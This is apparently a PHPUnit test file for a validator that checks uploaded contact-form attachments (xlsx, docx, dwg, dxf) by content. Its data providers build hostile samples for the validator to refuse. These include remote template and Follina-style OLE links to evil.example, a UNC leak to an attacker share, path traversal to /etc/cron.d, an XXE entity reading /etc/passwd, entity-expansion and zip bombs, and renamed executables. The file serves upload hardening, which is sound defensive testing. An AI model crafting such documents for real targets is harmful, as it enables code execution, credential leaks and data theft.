<?php

declare(strict_types=1);

namespace App\Tests\Unit\Contact;

use App\Core\Contact\Application\ContactAttachmentTypes;
use App\Core\Contact\Infrastructure\DependencyInjection\ContactAttachmentTypesPass;
use App\Core\Media\Application\DocumentRejected;
use App\Tests\Support\AttachmentSamples as Sample;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Group;
use PHPUnit\Framework\TestCase;
use Symfony\Component\DependencyInjection\ContainerBuilder;
use Symfony\Component\Filesystem\Filesystem;

/** The content check per attachment type (#1160, R-95-40): the structure decides, never the name; hostile variants are refused. */
#[Group('critical')]
final class ContactAttachmentTypesTest extends TestCase
{
    private string $directory = '';

    protected function setUp(): void
    {
        $this->directory = sys_get_temp_dir() . '/attachment-types-' . bin2hex(random_bytes(6));
        new Filesystem()->mkdir($this->directory);
    }

    protected function tearDown(): void
    {
        new Filesystem()->remove($this->directory);
    }

    /** @return iterable<string, array{string}> */
    public static function types(): iterable
    {
        foreach (array_keys(ContactAttachmentTypes::MIME) as $extension) {
            yield $extension => [$extension];
        }
    }

    #[DataProvider('types')]
    public function testAValidSampleOfEachTypePassesWithItsMimeAndOnlyUnderItsOwnExtension(string $extension): void
    {
        $path = $this->file(Sample::of($extension));

        self::assertSame(ContactAttachmentTypes::MIME[$extension], ContactAttachmentTypes::inspect($path, strtoupper($extension)));

        foreach (array_diff(array_keys(ContactAttachmentTypes::MIME), [$extension]) as $other) {
            $this->refused($path, $other);
        }

        foreach (['exe', 'html', 'svg', 'zip', ''] as $foreign) {
            $this->refused($path, $foreign);
        }
    }

    /** @return iterable<string, array{string, string}> */
    public static function hostile(): iterable
    {
        $macro = 'application/vnd.ms-excel.sheet.macroEnabled.main+xml';

        yield 'xlsm content type' => [Sample::xlsx(main: $macro), 'xlsx'];

        yield 'docm content type' => [Sample::docx(main: 'application/vnd.ms-word.document.macroEnabled.main+xml'), 'docx'];

        yield 'vba project' => [Sample::xlsx(['xl/vbaProject.bin' => 'MZ']), 'xlsx'];

        yield 'vba project in a docx' => [Sample::docx(['word/vbaProject.bin' => 'MZ']), 'docx'];

        yield 'macro sheet' => [Sample::xlsx(['xl/macrosheets/sheet1.xml' => '<x/>']), 'xlsx'];

        yield 'external link part' => [Sample::xlsx(['xl/externalLinks/externalLink1.xml' => '<x/>']), 'xlsx'];

        yield 'remote template' => [Sample::docx(['word/_rels/document.xml.rels' => '<Relationships><Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>']), 'docx'];

        yield 'embedded object' => [Sample::xlsx(['xl/embeddings/oleObject1.bin' => 'x']), 'xlsx'];

        yield 'executable inside' => [Sample::docx(['word/payload.exe' => 'MZ']), 'docx'];

        yield 'path traversal entry' => [Sample::xlsx(['../../evil.xml' => '<x/>']), 'xlsx'];

        yield 'absolute path entry' => [Sample::xlsx(['/etc/cron.d/evil' => 'x']), 'xlsx'];

        yield 'backslash traversal entry' => [Sample::docx(['..\\evil.xml' => '<x/>']), 'docx'];

        yield 'zip bomb by declared size' => [self::bomb(), 'xlsx'];

        yield 'too many entries' => [Sample::xlsx(self::many(ContactAttachmentTypes::ZIP_ENTRIES + 1)), 'xlsx'];

        yield 'plain zip without content types' => [Sample::zip(['a.txt' => 'hello']), 'xlsx'];

        yield 'xlsx declared as docx' => [Sample::xlsx(), 'docx'];

        yield 'docx declared as xlsx' => [Sample::docx(), 'xlsx'];

        yield 'html renamed xlsx' => ['<!doctype html><script>alert("ATTACHMENT_CANARY")</script>', 'xlsx'];

        yield 'truncated zip' => [substr(Sample::xlsx(), 0, 60), 'xlsx'];

        yield 'dwg with the wrong magic' => ['AC0999' . str_repeat("\0", 400), 'dwg'];

        yield 'dwg with a non-digit version' => ['AC10XX' . str_repeat("\0", 400), 'dwg'];

        yield 'dwg too small' => ['AC1032', 'dwg'];

        yield 'dwg with leading junk' => ["<html>\n" . Sample::dwg(), 'dwg'];

        yield 'dxf without a section header' => ["  0\nHTML\n  0\nEOF\n", 'dxf'];

        yield 'dxf without the end marker' => ["  0\nSECTION\n  2\nHEADER\n", 'dxf'];

        yield 'dxf with a NUL byte' => ["  0\nSECTION\n  2\nHEADER\n\0  0\nEOF\n", 'dxf'];

        yield 'renamed windows executable' => ["MZ\x90\x00\x03" . str_repeat("\0", 400), 'dwg'];

        yield 'renamed windows executable as xlsx' => ["MZ\x90\x00\x03" . str_repeat("\0", 400), 'xlsx'];

        yield 'renamed elf executable' => ["\x7fELF" . str_repeat("\0", 400), 'dxf'];

        yield 'html renamed dxf' => ['<!doctype html><script>alert(1)</script>', 'dxf'];

        yield 'empty' => ['', 'xlsx'];
    }

    /** @return iterable<string, array{string, string, string}> content, extension and the reason the check must name */
    public static function bypasses(): iterable
    {
        $rel = static fn (string $attributes): string => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" ' . $attributes . '/></Relationships>';
        $schema = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/';
        $settings = static fn (string $xml): string => Sample::docx(['word/_rels/settings.xml.rels' => $xml]);
        $types = static fn (string $body): string => '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' . $body . '</Types>';
        $word = 'application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml';

        yield 'remote template, single quotes' => [$settings($rel("Type='" . $schema . "attachedTemplate' Target='http://evil.example/t.dotm' TargetMode='External'")), 'docx', 'relationship'];

        yield 'remote template, spaces around the equals sign' => [$settings($rel('Type = "' . $schema . 'attachedTemplate" Target = "http://evil.example/t.dotm" TargetMode = "External"')), 'docx', 'relationship'];

        yield 'remote template, character reference in the type' => [$settings($rel('Type="' . $schema . 'attached&#84;emplate" Target="http://evil.example/t.dotm" TargetMode="External"')), 'docx', 'relationship'];

        yield 'remote template, mixed case TargetMode' => [$settings($rel('Type="' . $schema . 'attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="EXTERNAL"')), 'docx', 'relationship'];

        yield 'remote template in UTF-16 with a byte-order mark' => [$settings("\xFF\xFE" . mb_convert_encoding($rel('Type="' . $schema . 'attachedTemplate" Target="http://evil.example/t" TargetMode="External"'), 'UTF-16LE', 'UTF-8')), 'docx', 'encoding'];

        yield 'remote template in UTF-16 without a byte-order mark' => [$settings(mb_convert_encoding($rel('Type="' . $schema . 'attachedTemplate" Target="http://evil.example/t" TargetMode="External"'), 'UTF-16BE', 'UTF-8')), 'docx', 'encoding'];

        yield 'declared legacy encoding' => [$settings(str_replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="ISO-8859-1"?>', $rel('Type="' . $schema . 'styles" Target="styles.xml"'))), 'docx', 'doctype-or-encoding'];

        yield 'remote template under an upper-case RELS name' => [Sample::docx(['word/_rels/settings.xml.RELS' => $rel('Type="' . $schema . 'attachedTemplate" Target="http://evil.example/t" TargetMode="External"')]), 'docx', 'relationship'];

        yield 'external ole object (follina style), single quotes' => [Sample::docx(['word/_rels/document.xml.rels' => $rel("Type='" . $schema . "oleObject' Target='http://evil.example/x.html!' TargetMode='External'")]), 'docx', 'relationship'];

        yield 'ole object outside embeddings' => [Sample::docx(['word/o.bin' => 'x', 'word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'oleObject" Target="o.bin"')]), 'docx', 'relationship'];

        yield 'alt chunk' => [Sample::docx(['word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'aFChunk" Target="chunk.rtf"')]), 'docx', 'relationship'];

        yield 'embedded package under any name' => [Sample::docx(['word/media/p.xlsm' => 'x', 'word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'package" Target="media/p.xlsm"')]), 'docx', 'relationship'];

        yield 'external image (UNC leak)' => [Sample::docx(['word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'image" Target="file://attacker/share/x.png" TargetMode="External"')]), 'docx', 'relationship'];

        yield 'internal target that is a URL' => [Sample::docx(['word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'image" Target="https://attacker.example/x.png"')]), 'docx', 'relationship'];

        yield 'activex control relationship outside activeX' => [Sample::docx(['word/_rels/document.xml.rels' => $rel('Type="' . $schema . 'control" Target="c.xml"')]), 'docx', 'relationship'];

        yield 'external link relationship' => [Sample::xlsx(['xl/_rels/workbook.xml.rels' => $rel('Type="' . $schema . 'externalLink" Target="other.xlsx" TargetMode="External"')]), 'xlsx', 'relationship'];

        yield 'macro type with a character reference and a decoy main part' => [Sample::xlsx(['[Content_Types].xml' => $types('<Override PartName="/decoy.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macro&#69;nabled.main+xml"/>')]), 'xlsx', 'content-type'];

        yield 'vba default type with a character reference' => [Sample::xlsx(['[Content_Types].xml' => $types('<Default Extension="bin" ContentType="application/vnd.ms-office.vba&#80;roject"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'), 'xl/code.bin' => 'x']), 'xlsx', 'content-type'];

        yield 'activex content type' => [Sample::docx(['[Content_Types].xml' => $types('<Override PartName="/word/document.xml" ContentType="' . $word . '"/><Override PartName="/word/c.xml" ContentType="application/vnd.ms-office.activeX+xml"/>')]), 'docx', 'content-type'];

        yield 'upper-case content types part with macro content' => [Sample::zip(['[CONTENT_TYPES].XML' => $types('<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>'), '_rels/.rels' => $rel('Type="' . $schema . 'officeDocument" Target="word/document.xml"'), 'word/document.xml' => '<w/>']), 'docx', 'content-type'];

        yield 'main type only on a decoy part' => [Sample::docx(['[Content_Types].xml' => $types('<Override PartName="/decoy.xml" ContentType="' . $word . '"/>')]), 'docx', 'main-type'];

        yield 'two document kinds in one package' => [Sample::docx(['[Content_Types].xml' => $types('<Override PartName="/word/document.xml" ContentType="' . $word . '"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>')]), 'docx', 'main-type'];

        yield 'doctype with entities in a relationship part' => [$settings('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">&b;</Relationships>'), 'docx', 'doctype-or-encoding'];

        yield 'doctype with an external entity in the content types' => [Sample::docx(['[Content_Types].xml' => '<?xml version="1.0"?><!DOCTYPE t [<!ENTITY x SYSTEM "file:///etc/passwd">]><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">&x;</Types>']), 'docx', 'doctype-or-encoding'];

        yield 'malformed relationship part' => [$settings('<Relationships><Relationship'), 'docx', 'xml'];

        yield 'duplicate names that differ in case' => [Sample::docx(['WORD/DOCUMENT.XML' => '<x/>']), 'docx', 'duplicate'];

        yield 'consistent entry over the size limit' => [self::oversized(), 'xlsx', 'size'];
    }

    #[DataProvider('bypasses')]
    public function testEveryKnownBypassIsRefusedForItsOwnReason(string $content, string $extension, string $reason): void
    {
        try {
            ContactAttachmentTypes::inspect($this->file($content), $extension);
            self::fail('The file must be refused (' . $reason . ').');
        } catch (DocumentRejected $failure) {
            self::assertStringContainsString('(' . $reason . ')', $failure->getMessage());
        }
    }

    public function testPackagePartsThatExpandBeyondTheBudgetAreRefusedFastAndWithBoundedMemory(): void
    {
        $filler = '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><!--' . str_repeat('A', 1024 * 1024 - 200) . '--></Relationships>';
        $entries = [];

        for ($index = 0; $index < 60; ++$index) {
            $entries['word/_rels/part' . $index . '.xml.rels'] = $filler;
        }
        $zip = Sample::docx($entries);
        unset($entries, $filler);
        self::assertLessThan(300 * 1024, \strlen($zip), 'A small upload.');
        $path = $this->file($zip);
        memory_reset_peak_usage();
        $before = memory_get_peak_usage();
        $started = hrtime(true);

        try {
            ContactAttachmentTypes::inspect($path, 'docx');
            self::fail('The expanding parts must be refused.');
        } catch (DocumentRejected $failure) {
            self::assertStringContainsString('(xml-size)', $failure->getMessage());
        }
        self::assertLessThan(64 * 1024 * 1024, memory_get_peak_usage() - $before, 'Peak memory stays bounded by the cap, not by the declared sizes.');
        self::assertLessThan(2.0, (hrtime(true) - $started) / 1e9);
    }

    public function testMorePartsThanTheLimitAreRefused(): void
    {
        $entries = [];

        for ($index = 0; $index < 70; ++$index) {
            $entries['word/_rels/p' . $index . '.xml.rels'] = '<Relationships/>';
        }

        $this->refused($this->file(Sample::docx($entries)), 'docx');
    }

    public function testGenuineOfficePartsStillPass(): void
    {
        $schema = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/';
        $rels = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            . '<Relationship Id="a" Type="' . $schema . 'hyperlink" Target="https://example.org/" TargetMode="External"/>'
            . '<Relationship Id="b" Type="' . $schema . 'image" Target="media/image1.svg"/>'
            . '<Relationship Id="c" Type="' . $schema . 'printerSettings" Target="../printerSettings/printerSettings1.bin"/></Relationships>';
        $path = $this->file(Sample::xlsx(['xl/_rels/workbook.xml.rels' => $rels, 'xl/media/image1.svg' => '<svg/>', 'xl/printerSettings/printerSettings1.bin' => 'x']));

        self::assertSame(ContactAttachmentTypes::MIME['xlsx'], ContactAttachmentTypes::inspect($path, 'xlsx'));
    }

    #[DataProvider('hostile')]
    public function testHostileVariantsAreRefused(string $content, string $extension): void
    {
        $this->refused($this->file($content), $extension);
    }

    public function testASymlinkAndAMissingFileAreRefused(): void
    {
        $target = $this->file(Sample::dwg());
        symlink($target, $this->directory . '/link');

        $this->refused($this->directory . '/link', 'dwg');
        $this->refused($this->directory . '/missing', 'dwg');
    }

    public function testAnUnknownConfiguredTypeFailsTheContainerBuildWithTheListOfAllowedTypes(): void
    {
        $container = new ContainerBuilder();
        $container->setParameter('app.contact.attachments', ['enabled' => true, 'types' => ['pdf', 'XLSX', '.dwg']]);
        new ContactAttachmentTypesPass()->process($container);
        $this->addToAssertionCount(1);

        foreach (['exe', 'html', 'svg', 'zip', 'xlsm', 'docm'] as $type) {
            $container->setParameter('app.contact.attachments', ['enabled' => true, 'types' => ['pdf', $type]]);

            try {
                new ContactAttachmentTypesPass()->process($container);
                self::fail($type . ' must fail the build.');
            } catch (\InvalidArgumentException $failure) {
                self::assertStringContainsString('"' . $type . '" has no content check', $failure->getMessage());
                self::assertStringContainsString('pdf, xlsx, docx, dwg, dxf', $failure->getMessage());
            }
        }
    }

    private function refused(string $path, string $extension): void
    {
        try {
            ContactAttachmentTypes::inspect($path, $extension);
            self::fail('The file must be refused as ' . $extension . '.');
        } catch (DocumentRejected) {
            $this->addToAssertionCount(1);
        }
    }

    private function file(string $content): string
    {
        $path = $this->directory . '/' . bin2hex(random_bytes(4));
        file_put_contents($path, $content);

        return $path;
    }

    /** A package whose directory declares more than the total limit: never read, only counted. */
    private static function bomb(): string
    {
        $zip = Sample::xlsx(['xl/big.xml' => str_repeat('A', 1_000_000)]);
        // Rewrite the declared uncompressed size of the entry in the central directory to 400 MiB.
        $needle = pack('V', 1_000_000);

        // The central directory header of xl/big.xml holds the sizes 20 bytes before the name length field.
        for ($offset = 0; false !== ($found = strpos($zip, "PK\x01\x02", $offset)); $offset = $found + 4) {
            $length = (int) (unpack('v', substr($zip, $found + 28, 2))[1] ?? 0);

            if ('xl/big.xml' === substr($zip, $found + 46, $length)) {
                self::assertSame($needle, substr($zip, $found + 24, 4));

                return substr($zip, 0, $found + 24) . pack('V', 400 * 1024 * 1024) . substr($zip, $found + 28);
            }
        }
        self::fail('The sample has no central directory entry.');
    }

    /** A consistent package whose one entry really is 101 MiB of zeros: about 100 KB compressed, refused by the declared size before anything is read. */
    private static function oversized(): string
    {
        $big = tempnam(sys_get_temp_dir(), 'zip-big-');
        $handle = fopen((string) $big, 'wb');

        if (false === $handle) {
            throw new \RuntimeException('no temp file');
        }

        for ($block = 0; $block < 101; ++$block) {
            fwrite($handle, str_repeat("\0", 1024 * 1024));
        }
        fclose($handle);
        $zip = new \ZipArchive();
        $out = tempnam(sys_get_temp_dir(), 'zip-out-');
        $zip->open((string) $out, \ZipArchive::CREATE|\ZipArchive::OVERWRITE);
        $zip->addFromString('[Content_Types].xml', '<Types/>');
        $zip->addFile((string) $big, 'xl/big.bin');
        $zip->close();
        $data = (string) file_get_contents((string) $out);
        unlink((string) $big);
        unlink((string) $out);

        return $data;
    }

    /** @return array<string, string> */
    private static function many(int $count): array
    {
        $entries = [];

        for ($index = 0; $index < $count; ++$index) {
            $entries['xl/worksheets/s' . $index . '.xml'] = '<x/>';
        }

        return $entries;
    }
}
